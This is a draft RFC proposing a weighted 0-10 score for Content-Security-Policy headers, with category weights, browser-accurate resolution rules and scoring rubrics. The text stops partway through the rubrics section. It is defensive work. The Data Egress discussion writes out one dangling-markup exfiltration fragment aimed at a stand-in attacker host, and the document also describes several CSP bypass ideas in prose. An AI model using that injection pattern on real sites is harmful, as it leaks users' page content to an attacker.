# CSP Index: Putting a Number on "Yes, We Have a CSP"

> **Status:** Proposal / RFC
> **Version:** 0.3.1 (draft)
> **Author:** Jason Gillam

---

## Table of Contents

1. [Motivation](#1-motivation)
2. [What This Scores, and What It Does Not](#2-what-this-scores-and-what-it-does-not)
3. [Design Goals](#3-design-goals)
4. [The Eight Categories and Their Weights](#4-the-eight-categories-and-their-weights)
5. [Resolving the Policy Before You Score It](#5-resolving-the-policy-before-you-score-it)
6. [The Rubrics](#6-the-rubrics)
7. [Other Headers as Modifiers](#7-other-headers-as-modifiers)
8. [How the Number Gets Made](#8-how-the-number-gets-made)
9. [Worked Examples](#9-worked-examples)
10. [Leftover Edge Cases](#10-leftover-edge-cases)
11. [Tooling](#11-tooling)
12. [Limitations and Future Work](#12-limitations-and-future-work)
13. [What Changed Since 0.2](#13-what-changed-since-02)
14. [What Changed Since 0.1](#14-what-changed-since-01)
15. [References](#15-references)

---

## 1. Motivation

On a fair number of the web application tests I run, the response headers include a `Content-Security-Policy`, and I have learned not to get my hopes up when I see one. More often than not the policy turns out to be something like `default-src 'self' 'unsafe-inline' 'unsafe-eval' https:`, which stops approximately nothing I care about. I can only guess at how it got there (my guess is usually that a scanner or an auditor said "add a CSP," and somebody did exactly that and no more), but the pattern is consistent: a nearly or completely useless CSP that could easily be doing so much more to protect the application. The XSS I find later in the test fires happily under it.

Compare these two headers:

```
Content-Security-Policy: script-src *; object-src *
```

```
Content-Security-Policy: script-src 'nonce-VOSYT20SImp81YScafJexg==' 'strict-dynamic';
                         object-src 'none'; base-uri 'none'; form-action 'self';
                         frame-ancestors 'none'
```

A scanner that reports "CSP: present" treats those as the same result. They are not remotely the same result. The first one is no better than having no CSP at all, and it is arguably more annoying than having none, because a checkbox got ticked and everyone moved on. (I am not going to claim it is *worse* than no CSP. Under any sane model it cannot be, and I said otherwise in 0.1, which was sloppy.) The second one is close to what current best practice actually asks for.

The other half of this comes from data collection. I have been gathering CSP headers at scale in a companion project, [csp-lab](https://github.com/JGillam/csp-lab), which started life as "experimenting with gathering CSP data / statistics" and grew a six-component classification framework in `docs/csp-component-classifications.md`. That framework was applied across a dataset of 750,000+ sites, and the first six of the eight categories in this document grew directly out of it. Once you have a few hundred thousand policies in a table, "present" and "absent" stop being useful columns and you start wanting a number you can sort on. [Placeholder: distribution findings from that dataset, once they are written up.]

So the goal here is a continuous, weighted **score from 0 to 10**, where higher is better. A 10.0 means the header is about as restrictive as a header can be. A 0.0 means there is no CSP, or there is one that may as well not be there. Everything in between is meant to be traceable back to a specific directive value, so that when the number drops, you can point at the line that did it.

---

## 2. What This Scores, and What It Does Not

Let me scope this before anyone gets the wrong idea about what a 10.0 means.

The CSP Index scores **a header string**. It looks at the `Content-Security-Policy` header (plus a couple of complementary headers, see Section 7) and returns a number describing how much of the client-side attack surface that policy actually closes. That is the whole job.

It does not score the site. A policy can earn a 9.5 and sit in front of an application riddled with stored XSS, SQL injection, and a broken authorization model, and the score will still say 9.5, because the score is telling you about the policy and not about the code behind it. It also cannot tell you whether the nonce you are looking at is freshly generated per request (though it makes one cheap attempt, see rule 8), whether an allowlisted CDN happens to host attacker-controllable JSONP, or whether the policy is even reachable on the pages that matter.

So the claim here is a narrow one: for the one specific question of how much of a policy's protective value is actually there, you should be able to get a repeatable number instead of a yes or a no.

One more scoping note: the CSP Index is deliberately **not** a remediation tool. It tells you where the risk is concentrated, and the category breakdown will point you at the directive, but it does not generate a suggested policy for you. That is a different tool, and Google's CSP Evaluator already does a decent job of it.

---

## 3. Design Goals

**Automatic and verifiable.** The scorer takes a raw header string (and optionally a few other response headers) and returns a number. No human judgment at scoring time, and no configuration knobs, because a knob is just a way for two people to get two different answers for the same header.

**Attack-surface proportionality.** CSP directives do not protect against equally severe things. Script injection gets you arbitrary code execution in the user's session; style injection gets you a fairly constrained side channel and some UI redress. Those should not carry the same weight, and in this model they do not.

**Browser-accurate semantics.** A surprising amount of CSP scoring in the wild is a keyword search, which is how you end up penalizing a policy for `'unsafe-inline'` that browsers are ignoring anyway because a nonce is present in the same directive. The scorer has to model what the browser does with the source list, not what the string looks like. Most of Section 5 exists because of this goal.

**Tightening never lowers the score.** New as a stated goal in 0.3, though I had been leaning on it without saying so (it is the argument behind the origin-count tables in Section 6.3). If you remove a source from a list, or swap a wildcard for `'self'`, and the number goes down, that is a bug in the model. 0.2 had one of these: deleting `'strict-dynamic'` from a nonce-only `script-src` took the script value from 0.90 to 0.85. That row is fixed in Section 6.1.

**Graceful degradation, for seven of the eight categories.** A policy that covers seven attack surfaces and misses one should score noticeably better than a policy that covers none, and the weighted sum handles that. **Script execution is the deliberate exception.** It is allowed to cliff-edge, and it does, via the cap in Section 8. This was the single biggest correction from 0.1, where I said in prose that open script execution makes everything else academic and then built a formula that disagreed with me.

**Composable with other headers, within limits.** A few response headers (`X-Frame-Options`, mainly) genuinely overlap with a CSP directive. Those are recognized as modifiers on a specific category value, they never apply when the CSP directive that supersedes them is present, and they cannot move the score on their own.

---

## 4. The Eight Categories and Their Weights

Eight categories, in two groups. The first seven are the ones 0.2 had, with the same weights, still summing to 1.00. I am calling them the injection group, because each one is about what an attacker can get into the page, or do with markup once it is there. The eighth is new in 0.3. It is about what leaves the page, and it is scored apart from the other seven (Section 8 has the arithmetic).

| Category | Primary directive(s) | Falls back to | Weight | Attack surface |
|---|---|---|---|---|
| Script Execution | `script-src-elem`, `script-src-attr`, `script-src` | `default-src` | 0.40 | XSS; arbitrary JS in the user's session |
| Object / Plugin | `object-src` | `default-src` | 0.05 | `<object>` / `<embed>` content, `data:` embedding |
| Frame Embedding | `frame-ancestors` | *(none)* | 0.15 | Clickjacking and UI redress |
| Form Actions | `form-action` | *(none)* | 0.15 | Credential exfiltration by form hijacking |
| Base URI | `base-uri` | *(none)* | 0.10 | `<base>` injection; relative URL hijacking |
| Style Injection | `style-src-elem`, `style-src-attr`, `style-src` | `default-src` | 0.10 | CSS injection, selector-based data leaks, UI redress |
| Frame Content | `frame-src` | `child-src`, then `default-src` | 0.05 | Injected iframes; in-page phishing overlays |
| **Total** | | | **1.00** | |

| Category | Primary directive(s) | Falls back to | Share of the score | Attack surface |
|---|---|---|---|---|
| Data Egress | `connect-src`, `img-src` | `default-src` | 0.20 | Exfiltration by code or markup that is already in the page |

The seven weights in the first table are weights *within* the injection group, and the group as a whole is worth 0.80 of the score. If you would rather see one list of eight: script is effectively 0.32, frame embedding and form actions 0.12 each, base URI and style 0.08 each, object and frame content 0.04 each, and egress 0.20.

### Why these weights

**Script Execution (0.40).** This went up from 0.35 in 0.1, and honestly it could be argued higher still. JavaScript injection is the attack the whole mechanism was built to contain. If an attacker can run script in your origin, then your `form-action` is decorative (they can rewrite the form, or skip the form and post the credentials directly), your `base-uri` is decorative, and your `frame-ancestors` is beside the point because they are already inside. The weight is only half the story here; the cap in Section 8 does the heavy lifting. That is why the new Frame Content category is funded out of this weight (0.45 down to 0.40): with the cap in place, a nudge to the script weight changes very little, because for a bad script directive the cap is already what sets the number.

**Object / Plugin (0.05).** Down hard from 0.15, and I expect this to be the least controversial change in the document. Flash is gone, Java applets are gone, Silverlight is gone. What is left is `<object>` and `<embed>` pointing at `data:` URLs and at documents that can carry script in some rendering paths, which is real but small. `object-src 'none'` remains part of every strict CSP recipe and it costs nothing, so I am keeping the category rather than dropping it: it is defense-in-depth and it is scored that way.

**Frame Embedding (0.15).** Clickjacking is unglamorous, well understood, and still works. The thing that keeps this weight up is how frequently it is missed by accident: a site sets a tight `default-src` and assumes it is covered, and `frame-ancestors` does not fall back to `default-src`, so it is not covered at all.

**Form Actions (0.15).** Without `form-action`, an HTML injection that falls short of script execution can still repoint a login form at an attacker's endpoint. This is the directive that matters most exactly when your script controls held the line (i.e. the attacker got markup but not JavaScript), which is why it keeps a full 0.15 even though it looks minor next to XSS.

**Base URI (0.10).** `base-uri` stops an injected `<base>` tag from redirecting every relative URL on the page, including script sources. The risk needs a pre-existing HTML injection primitive, so on its own it is conditional. There is an open question buried in this weight that I would like to make clear: `base-uri` matters *most* precisely when you are using nonces, because a `<base>` injection can retarget a nonced relative script source at an attacker host (CSP3 §7.3). A flat 0.10 cannot express "this is cheap insurance normally and load-bearing under `'strict-dynamic'`." A conditional weight is a candidate for 0.3.

**Style Injection (0.10).** CSS injection leaks data through attribute selectors and timing, and it redresses UI convincingly. It is a genuine attack channel and it is also a slower, noisier, more constrained one than script execution, which is what the 0.10 is expressing.

**Frame Content (0.05).** New in 0.2. An injected iframe is the cheapest phishing overlay there is: a lookalike login form sitting inside the page the user already trusts, at the URL they already checked, under the padlock they already looked at. It needs no script execution and no compromised host, only an HTML injection primitive, and where `data:` is an allowed source the iframe carries its own document and needs no external host at all. It gets 0.05 and no more because of containment: the injected frame is cross-origin from the page around it, so it cannot read the parent DOM, touch the session, or exfiltrate anything the user does not type into it by hand. I will say plainly that 0.1 had this pair backwards. It gave `object-src` a category worth 0.15 for a plugin ecosystem that has been dead for years, and it gave `frame-src` nothing at all for an attack that works today. 0.2 fixes that.

**Data Egress (0.20 of the score).** New in 0.3, and it needs more defending than the rest because 0.2 left it out on purpose. My reasoning then was that `connect-src` only starts to matter once an attacker already has script execution, and by then you have bigger problems. The first half of that is true. In the second half I was assuming there is only one way to get script execution, which is to beat `script-src`.

There is another way: the attacker changes a script you already trust. A vendor tag that somebody else can edit, a CDN domain that changed hands, a poisoned dependency in your own bundle. In each of those the code runs because your `script-src` says it may, and no value of `script-src` would have stopped it, since allowing that source is the directive working as written. So for this whole class of attack you get nothing from the script category, and the question left over is one I never asked in 0.2: now that hostile code is running in the page, where can it send what it finds?

For `fetch`, XHR, `sendBeacon`, WebSocket and EventSource, the answer is whatever `connect-src` allows. For the oldest exfiltration trick there is (i.e. an image request with the data in the query string) it is whatever `img-src` allows, and that one does not always need script. Dangling markup injection, where an unclosed `<img src='https://attacker.example/?` swallows the page up to the next quote, is a scriptless way to leak page content, and a tight `img-src` is what gets the request refused.

Section 12 of 0.2 said I would add `connect-src` "if I can find a framing that survives the argument" I had made against it. The framing is the previous two paragraphs. What sent me looking for it was incident data. In November 2026 attackers got a loader into the per-customer snippets served by Optimizely's experimentation product, and Report URI checked the policies of the affected organizations against what the payload needed in order to work (their write-up is in the references). 68 had no CSP. 50 had one that allowed the payload and the data theft. 17 let the payload run and then blocked it from sending anything out, on `connect-src` alone. 24 blocked the payload outright. Under 0.2 I gave the directive that saved those 17 no credit whatsoever.

One incident is not a calibration, and I do not want a model fitted to this one, so let me be clear about where the 0.20 comes from. I am basing it on the mechanism, which holds for hostile code however it got into the page. I made it as large as 0.20 because this is the one category whose whole job starts after script is running. I made it no larger because CSP cannot close egress completely: a script that is willing to navigate the page can carry data out in the URL, and nothing in CSP3 stops it (`navigate-to` was struck from the spec). What these two directives take away are the quiet channels, the ones a skimmer can use on every page view without the user seeing anything.

> **What is not scored in 0.3.** The unscored directives are `media-src`, `font-src`, `worker-src` and `manifest-src`. `media-src` and `font-src` can carry a request to an attacker's host the same way `img-src` can. I left them out so the egress value stays traceable to two directives, and I expect someone to argue for adding them. `manifest-src` is hygiene. `worker-src` is a real surface but a small one, and its chain (`worker-src` -> `child-src` -> `script-src` -> `default-src`) means a strict script policy usually covers it without anyone having to think about it. In 0.2 this note also listed `connect-src` and `img-src`, with the reasoning that the Data Egress paragraphs above take apart. As before, if new attacks change the picture we rev the `model_version` (Section 8) and re-weight.

---

## 5. Resolving the Policy Before You Score It

This section is Layer 1, and it is where most of the work is. Before any rubric runs, you have to turn "whatever arrived in the response headers" into one effective source list per category. Nearly every rule below is either new in 0.2 or a correction of something 0.1 got wrong, and several of them are places where a straightforward implementation gets the opposite of the spec's answer.

**Rule 1. Only enforced policies are scored.** `Content-Security-Policy-Report-Only` enforces nothing; it reports. It is partitioned out before scoring and reported as a flag (`report_only_present`), never merged into the enforced policy. A site running a beautiful strict policy in report-only mode and nothing in enforcement mode scores exactly the same as a site with no CSP, because that is exactly the protection it has.

**Rule 2. Multiple enforced policies are scored independently, then maximized per category.** Multiple `Content-Security-Policy` headers, or a comma-separated policy list inside one header value, produce multiple policies. CSP3 §8.1 says each is enforced independently and content must satisfy all of them, so the effective restriction is the strictest one. Score each policy on its own, then take the **per-category maximum** across policies.

0.2 said minimum here, and that was backwards. On a scale where a higher value means more protection, the minimum picks out the *loosest* policy. The practical effect was ugly: a category that one policy does not mention scores 0.00 in that policy, the minimum takes it, and a second header containing nothing but `upgrade-insecure-requests` dragged Example A from 9.0 to 0.0. Sites do send headers like that. Of the 84 live policies I scored while testing this revision, four arrived as more than one policy, and one of those was a main policy plus a companion containing only `require-trusted-types-for 'script'`.

The maximum is still an approximation. Two policies that each allow a different CDN add up to one that allows neither, which is stricter than either policy alone, and I lose that by taking the maximum of two scores. So the result errs low, which is the side I would rather err on. The alternative is the one I already rejected: in 0.1 I said to use "the most restrictive value per directive," which sounds fine until you try to implement it, because there is no defined way to intersect `script-src 'self' https://a.example` with `script-src 'nonce-...' 'strict-dynamic'`.

**Order of operations:** maximize first, then finish. Take the per-category maximum across policies (for Data Egress, take it for the `connect-src` half and the `img-src` half separately), and apply the Section 7 modifiers, the Trusted Types adjustment and the Section 8 script cap once, afterwards, to the maximized values. Scoring each policy end to end and then keeping the best finished number is a different calculation, and it is not the one this document means.

**Rule 3. Within one policy, the first occurrence of a directive name wins.** If a policy contains `script-src 'self'; script-src *`, the effective value is `'self'` and the second one is ignored (CSP3 §2.2.1). This one matters because the obvious implementation gets it backwards: parse the policy into a dictionary with `directives[name] = value` and the *last* occurrence silently wins. That is also the basis of policy injection attacks, where an attacker who controls part of a reflected header appends a directive hoping to relax it. Under the spec they cannot relax an already-present directive, and the scorer needs to agree with the spec. (The PortSwigger policy injection technique works around this by adding a directive name that is *not* already present, e.g. `script-src-elem`, which is exactly why rule 5 resolves the `-elem` and `-attr` chains instead of stopping at `script-src`.)

**Rule 4. Keyword matching is on whole quoted tokens, never substrings.** `'wasm-unsafe-eval'` contains the string `unsafe-eval` and is a completely different, much narrower keyword. A substring search penalizes it as though it were the real thing. Tokenize the source list on whitespace and compare whole tokens.

**Rule 5. Use the spec's real fallback chains.** "Directive, else `default-src`" is not what CSP3 says. The chains that matter here:

| Category | Chain |
|---|---|
| Script, element context | `script-src-elem` -> `script-src` -> `default-src` |
| Script, attribute context | `script-src-attr` -> `script-src` -> `default-src` |
| Style, element context | `style-src-elem` -> `style-src` -> `default-src` |
| Style, attribute context | `style-src-attr` -> `style-src` -> `default-src` |
| Object / Plugin | `object-src` -> `default-src` |
| Frame Content | `frame-src` -> `child-src` -> `default-src` |
| Frame Embedding | `frame-ancestors`, no fallback |
| Form Actions | `form-action`, no fallback |
| Base URI | `base-uri`, no fallback |
| Data Egress, connect half | `connect-src` -> `default-src` |
| Data Egress, image half | `img-src` -> `default-src` |

Script Execution is scored as the **worse (lower) of the two resolved values**, element and attribute, and Style Injection likewise. The attribute context usually resolves to the same list as the element context, so most of the time this changes nothing; it exists for the policy that sets `script-src-elem 'nonce-...' 'strict-dynamic'` and leaves `script-src-attr` inheriting `'unsafe-inline'` from `default-src`, where inline event handlers still fire and the policy should not get full credit. A context that resolves to nothing is absent and takes part in the comparison at 0.00. `script-src-attr 'none'` written alone leaves the element context absent, every `<script>` runs, and it scores 0.00, not 1.00.

The three no-fallback directives deserve their own sentence, because this is the single most common CSP misunderstanding I run into on tests: a strict `default-src` does not give you clickjacking protection, form hijacking protection, or `<base>` protection. Those three have to be written out explicitly or they are simply unset.

**Rule 6. The `sandbox` directive is a precondition.** An enforced `sandbox` directive without `allow-scripts` means no script runs on that document at all, full stop, and Script, Object and Style are **raised to at least 0.98**, whatever the source lists say. Without `allow-forms`, Form Actions is raised to at least 0.98. (I stopped short of 1.00 because sandbox is coarse enough that people get it wrong.) In 0.3 the same floor applies to the `connect-src` half of Data Egress, since script that never runs never calls `fetch`. The image half is left alone, because an injected `<img>` still loads.

A floor and not an assignment, because an assignment would overwrite a category that has already earned more. `object-src 'none'` is worth 1.00 and it appears in every strict CSP recipe; `sandbox` only adds protection on top of it, so a rule that wrote 0.98 over that 1.00 would mean hardening a page lowered its score. That is the same inversion the origin-count tables in Section 6.3 are shaped to avoid, and it comes from the same place: a rule that sets a value without asking what was there. Set the `sandboxed` flag. Under 0.1's rubrics a fully sandboxed page with no other directives landed on that scale's worst possible result, which is about as wrong as this model can be.

Frame Content is deliberately not elevated by this rule. Sandbox flags propagate into nested browsing contexts, so an injected iframe inherits the restriction -- but it still *renders*. The lookalike login overlay that Section 6.7 is about is still drawn on the page, and whether the user's keystrokes reach anyone depends on `allow-forms`. That is a partial mitigation of a partly-visual attack, and picking a single precondition value for it would claim more precision than I have. Still an open question, now for 0.4.

**Rule 7. The `'strict-dynamic'` keyword is a precondition, applied before scoring.** If the effective script directive contains `'strict-dynamic'`, then all host-source, scheme-source, `'self'` and `'unsafe-inline'` tokens are discarded from the list before any rubric row is considered (CSP3 §6.7.1.1, §6.7.3.2 and §8.2). Browsers ignore them, so the scorer must too. That holds **whether or not the list has a nonce or hash**. Rule 10 makes one exception for `'unsafe-inline'`. Until 0.3.1 this rule only fired when a valid nonce or hash was present, and neither the spec nor any browser has that condition. The pre-request check returns at its `'strict-dynamic'` step before it ever looks at a host, the inline check refuses `'unsafe-inline'` as soon as it sees `'strict-dynamic'`, and Chromium, WebKit and Gecko all do the same (Section 13 has the evidence and a repro).

What is left after the discard decides the row:

- **A valid nonce or hash.** The 0.90 row, as before.
- **No nonce or hash at all.** No injected markup can run script. Every script the parser inserts is blocked, and only a script that is already running can insert one that is not. The 0.95 row in Section 6.1, not 1.00, because `'strict-dynamic'` still lets script that is running load anything (Section 6.1 has the argument). The scorer sets a `strict_dynamic_no_nonce` flag, because a page that sends this almost always meant to send a nonce and is running no script at all.
- **A nonce that fails rule 8.** The browser still honours that nonce, and no host in the list limits what it admits. This is the 0.65 row in Section 6.1, and it applies even when a valid nonce or hash sits beside the failing one.

Two limits on where this rule fires. It does not fire for a list written in `script-src-attr` itself. The spec says `'strict-dynamic'` there turns off `'unsafe-inline'` for event handlers, and Chromium agrees. But WebKit only recognises the keyword in `script-src`, `script-src-elem` and `default-src`, so `script-src-attr 'strict-dynamic' 'unsafe-inline'` runs every injected event handler in Safari (Section 13 has the repro). A `script-src-attr` list that *inherits* `'strict-dynamic'` from `script-src` or `default-src` is covered as normal.

The second limit is that this is for the script lists and nothing else: a `style-src`, `object-src` or `frame-src` that inherits the same tokens from `default-src` keeps its hosts and schemes in the browser, so it keeps them here. (Until 0.3 the JavaScript implementation applied the rule to every list. On the policy I tested, writing the recipe below into `default-src` instead of `script-src` was worth a full point.) This is not a hypothetical: the backward-compatible strict policy that the CSP3 spec and Google's own strict CSP guidance both recommend looks like `'nonce-...' 'strict-dynamic' 'unsafe-inline' https: http:`, and 0.1 scored it **0.95** because the `https:` token matched the wildcard row on the way down the first-match tree. The recommended policy scored almost as badly as no policy. That was the bug that convinced me 0.1 needed a structural fix rather than a tuning pass.

**Rule 8. Nonce validity has a minimum, and there is a cheap check for static nonces.** A nonce counts as a nonce only if its base64 payload decodes to at least 16 bytes, per the CSP3 §7.1 SHOULD of at least 128 bits of entropy. Anything shorter is treated as no nonce at all and flagged `weak_nonce`. The one exception is a list with `'strict-dynamic'`. There the browser's honouring of that nonce is the only gate left, so rule 7 gives it a row of its own. A `'nonce-'` token whose payload fails the CSP3 grammar is different again: it is empty, or holds a character base64 cannot. Browsers do not treat it as a nonce at all (CSP3 §2.3.1), so it is dropped before rules 7 and 8, as a token that allows nothing. `'nonce-'` with nothing after it is what a page sends when the template that should fill in the nonce did not run. Scoring it as a weak nonce would put that page on the 0.05 row, for a policy that runs no script at all (Example G). (0.1's worked example used `'nonce-abc123'`, which under 0.2 would be flagged. I am not proud of that.) Additionally, in `--url` mode the CLI fetches the page twice: if the nonce value is identical across both responses then it is effectively a password that ships with every page, so it is treated as no nonce and flagged `static_nonce`. Two fetches is not a rigorous randomness test and it will not catch a nonce that cycles through a small pool, but it catches the hardcoded case, which is the common one.

**Rule 9. Meta-delivered CSP is not parsed in 0.2.** Policies delivered by `<meta http-equiv>` require fetching and parsing the document body, which puts this outside header-level analysis. If a future version does parse them, it must discard `frame-ancestors`, `sandbox` and `report-uri` from meta policies, because browsers ignore those in meta delivery (CSP3 §3.3), and crediting them would inflate the score for protections that are not actually in effect.

**Rule 10. An `'unsafe-inline'` token is neutralized by a valid nonce or hash in the same directive.** This is unchanged from 0.1 in substance, but it now depends on rule 8: the neutralization only happens if the nonce is actually valid. `'unsafe-inline'` alongside a 4-byte nonce is active `'unsafe-inline'`.

That stays true under `'strict-dynamic'`: when a list's only nonces fail rule 8, rule 7 leaves its `'unsafe-inline'` in place, active, and the list lands on the 0.05 row. Browsers ignore `'unsafe-inline'` whenever any nonce is present, so this is a deliberate pessimism, not browser behaviour. It also means `'nonce-abc123' 'strict-dynamic'` (0.65) and the same list with `'unsafe-inline'` (0.05) score differently, though browsers treat them alike. It is frozen at what 0.3.0 gave these lists, so that a patch never raises the score of a nonce that may be static, until 0.4 redesigns rule 8 (Section 12).

**Rule 11. A host source with a bare `*` for its host is a wildcard.** `https://*` allows every HTTPS origin, which makes it the scheme source `https:` with a few extra characters, and `*:443` is no better. 0.2 counted each of these as one external host, so `script-src https://*` scored 0.50 where `script-src *` scored 0.10. Score them on the wildcard row of whichever table applies. A wildcard *subdomain* such as `https://*.example.com` is still an ordinary host source.

### Terminology

- **Effective source list.** What is left for a category after rules 1 through 11 have run.
- **Absent.** No effective directive covers the category, either because nothing in the chain is present or because the category has no fallback and its directive was not written.
- **Active `'unsafe-inline'`.** `'unsafe-inline'` present and not neutralized by a valid nonce or hash.
- **Valid nonce or hash.** A `'nonce-...'` whose payload decodes to at least 16 bytes and is not known-static, or a `'sha256-'` / `'sha384-'` / `'sha512-'` source.
- **Host source.** An origin like `https://cdn.example.com`. **Scheme source** means a bare `https:`, `http:`, `data:` or `blob:`.

---

## 6. The Rubrics

Every category returns a protection value `p` in [0.00, 1.00], where 1.00 means the category is fully closed and 0.00 means it is fully exposed. All rubrics are evaluated against the effective source list from Section 5.

One rule applies to every table below: **these are not first-match decision trees.** You pick the row that describes the trust model of the source list, and where more than one row genuinely describes it, you take the **lowest-scoring** row. This matters for lists like `'self' 'unsafe-inline' https:`, where both the scheme-source row and the active-`'unsafe-inline'` row apply and the answer is the lower of the two.

That rule only produces an answer if *some* row applies. An earlier draft of this version had four tables where a legal source list matched no row at all, which is 0.1's unreachable-row failure wearing a different hat: either way the implementer is left to pick. Two supporting rules close it:

**Every table below is exhaustive.** For each category, any effective source list matches at least one row. Where a table distinguishes counts of external origins, the rows cover 0, 1, 2 and 3-or-more, so there is no gap to fall into. An implementation that finds no applicable row has found a bug in this document, and should say so loudly rather than picking a value.

**The `'none'` row is exclusive.** Exhaustiveness cuts both ways: `'none'` and an empty source list also have zero external origins, so on a count-keyed table they would match the zero-origin row as well, and the lowest-row rule would then quietly prefer 0.92 over the 1.00 that `'none'` has earned. When the `'none'` row applies, no other row does.

**A keyword-only list is an empty list.** A source list containing no source expressions -- only keywords the rubric handles as deductions -- is scored as an empty source list. `script-src 'unsafe-eval'` blocks every script load and then permits `eval()` on what never loaded, so it scores as `'none'` (1.00) with the deduction applied (0.85). Reading it as "undefined" or as a bare `'unsafe-eval'` penalty gets a very restrictive directive badly wrong.

0.3 widens that to any token that allows nothing in the list being scored: drop those tokens before picking a row. `'report-sample'` and the `'report-sha256'` family allow nothing anywhere. `'strict-dynamic'`, `'unsafe-eval'` and `'wasm-unsafe-eval'` allow nothing in a style list. And in every list that only names origins (object, frame embedding, form actions, base URI, frame content, and both halves of egress), every keyword except `'self'` and `'none'` allows nothing, a nonce included, because a nonce only means something on a script or style element. So `script-src 'report-sample'` is `script-src 'none'` to a browser and scores 1.00, and an `object-src` that inherits a nonce and nothing else from `default-src` scores 1.00 as well. The JavaScript implementation used to find no row for lists like these and score them as absent, which gave the tightest list there is the worst value there is. It also meant that removing the last host from `object-src 'report-sample' https://x.example` lowered the score.

### 6.1 Script Execution

The script rubric is a **base value plus deductions**, which is the other structural change in 0.2. The 0.1 version was a first-match tree, and it had two problems I could not tune my way out of. First, it had no row for `script-src 'none'`, so the correct answer for the most restrictive possible value was undefined and fell through to whatever the implementer felt like. Second, because the tree matched on one condition and stopped, `'strict-dynamic' 'nonce-...' 'unsafe-eval'` matched the "`'unsafe-eval'` only" row and landed at **0.55**, scoring a strict nonce policy with one legacy `eval()` dependency worse than a plain `'self'` allowlist. Separating the trust model from the specific relaxations fixes both.

**Step 1.** Pick the one base-value row that describes the trust model of the effective source list, after rules 6 through 8 have been applied. If two rows describe it (e.g. `'self' 'unsafe-inline' https:` is both a scheme-source list and an active-`'unsafe-inline'` list), take the lower one. IMPORTANT: an implementation that walks the table top to bottom and stops at the first hit will get this wrong, and Example C shows exactly where.

The four tokens Step 2 handles as deductions -- `'unsafe-eval'`, `'unsafe-hashes'`, `'wasm-unsafe-eval'` and `blob:` -- take no part in choosing the base row. Strip them first, so nothing is charged for twice. This is why `blob:` does not appear in the scheme-source row, and it settles `script-src blob:`: stripping `blob:` leaves an empty list, so the base is 1.00 and the deduction brings it to 0.90. That is the right answer. Minting a blob URL takes script that is already running, so a directive allowing only `blob:` loads nothing an attacker can reach without already having won.

| Effective source list | Base `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| Valid nonce or hash and nothing else: no `'self'`, no host or scheme sources, no `'strict-dynamic'` | 0.95 |
| `'strict-dynamic'` with no nonce or hash at all (rule 7) | 0.95 |
| `'strict-dynamic'` with a valid nonce or hash | 0.90 |
| `'self'`, no external hosts, with or without a valid nonce or hash | 0.70 |
| `'strict-dynamic'` with a nonce that fails rule 8, with or without a valid nonce or hash beside it | 0.65 |
| Valid nonce or hash **plus** 1-2 external host origins, no `'strict-dynamic'` | 0.60 |
| Valid nonce or hash **plus** 3+ external host origins, no `'strict-dynamic'` | 0.50 |
| External host allowlist, 1-2 origins, no nonce (with or without `'self'`) | 0.50 |
| External host allowlist, 3+ origins, no nonce (with or without `'self'`) | 0.40 |
| Wildcard `*`, a scheme source (`https:`, `http:`), or `data:`, and not discarded by rule 7 | 0.10 |
| Active `'unsafe-inline'` (no valid nonce or hash) | 0.05 |
| Directive absent | 0.00 |

A few of those rows need defending.

The nonce-only row moved from 0.85 to 0.95 in 0.3, and it now sits above `'strict-dynamic'` where it used to sit below. I had those two the wrong way round and I cannot reconstruct why. A list with a nonce and nothing else runs only the scripts you stamped. Add `'strict-dynamic'` and the browser also runs whatever those scripts go on to load, so the second list allows strictly more than the first and should not be the one with the higher number. Most real sites cannot use the nonce-only form, because anything that injects its own script tags breaks under it, which is the whole reason `'strict-dynamic'` exists. 0.90 is still an excellent value. But the list that allows less gets the larger number.

The `'self'` row now covers `'self'` with a nonce as well. In 0.2, `script-src 'self' 'nonce-...'` fell into the nonce-only row and scored 0.85, above `'self'` alone at 0.70. The allowlist argument two paragraphs down applies to your own origin too: the nonce adds a safe path and closes nothing, and every script file on your origin can still be loaded by injected markup. So `'self'` scores 0.70 with or without one.

`'strict-dynamic'` with no nonce or hash at all scores 0.95 as of 0.3.1. 0.3 put it at 0.65. Worse, the lowest-row rule was then free to read hosts and schemes the browser had already thrown away, so `'strict-dynamic' 'unsafe-inline' https:` scored 0.05 for a list that runs no script from injected markup at all (Example G). The 0.65 meant "this is genuinely restrictive and you have almost certainly misconfigured it." Both halves are true, but the second half is about the configuration, and this number is about protection, so the misconfiguration now goes in the `strict_dynamic_no_nonce` flag. The old value also broke the tightening goal: adding a nonce to bare `'strict-dynamic'` took it from 0.65 to 0.90, so the score went up as the list allowed more.

Why 0.95 and not the 1.00 of `'none'`: against injected markup the two are the same, but `'strict-dynamic'` is not inert. Any script that does get running can load more script from anywhere, and this table already charges for powers that only matter once script is running, instead of dropping them (`blob:` and the eval keywords in Step 2). One such path is real here. Script in another document on the same origin that this policy does not cover can insert a script into this page, and `'strict-dynamic'` admits it where `'none'` would not. The table's own price for `'strict-dynamic'` is 0.05 (nonce-only 0.95 against nonce plus `'strict-dynamic'` 0.90), so 1.00 less that price is 0.95. It is also at or above 0.90, which the tightening goal requires, because removing the nonce from `'nonce-...' 'strict-dynamic'` allows strictly less.

The 0.65 row now holds only the case where a nonce is present but fails rule 8. The browser honours a short nonce, so scripts carrying it run and can load anything, and no host in the list limits that. Rule 8 gives the nonce no credit, so it does not get the 0.90 row. But it is not nothing, so it does not get 0.95 either. 0.65 is the value 0.3 already gave `'nonce-abc123' 'strict-dynamic'`, kept so that a patch does not reopen rule 8. The row applies even when a valid nonce or hash sits beside the failing one. Under 0.3.0 that list scored 0.90, so adding a valid nonce to `'nonce-abc123' 'strict-dynamic'` raised it from 0.65, and the failing nonce is still on the page for an attacker to use. It is too generous for a *static* nonce, which an attacker can copy off any page, and that is on the list for 0.4 (Section 12). When `'unsafe-inline'` is also written in the list, rule 10 keeps it active and the 0.05 row wins, as in 0.3.0.

The nonce-plus-hosts rows sit exactly 0.10 above their no-nonce equivalents, and that small gap is on purpose. Adding a nonce to an allowlist without adding `'strict-dynamic'` does not remove the allowlist; the CDN is still trusted and still the weak link. Weichselbaum et al. found that roughly three quarters of distinct policies with script allowlists were bypassable ("CSP Is Dead, Long Live CSP!", CCS 2016), and bolting a nonce onto one of those policies does not make the allowlisted host stop hosting the gadget. The nonce adds a safe path and closes nothing.

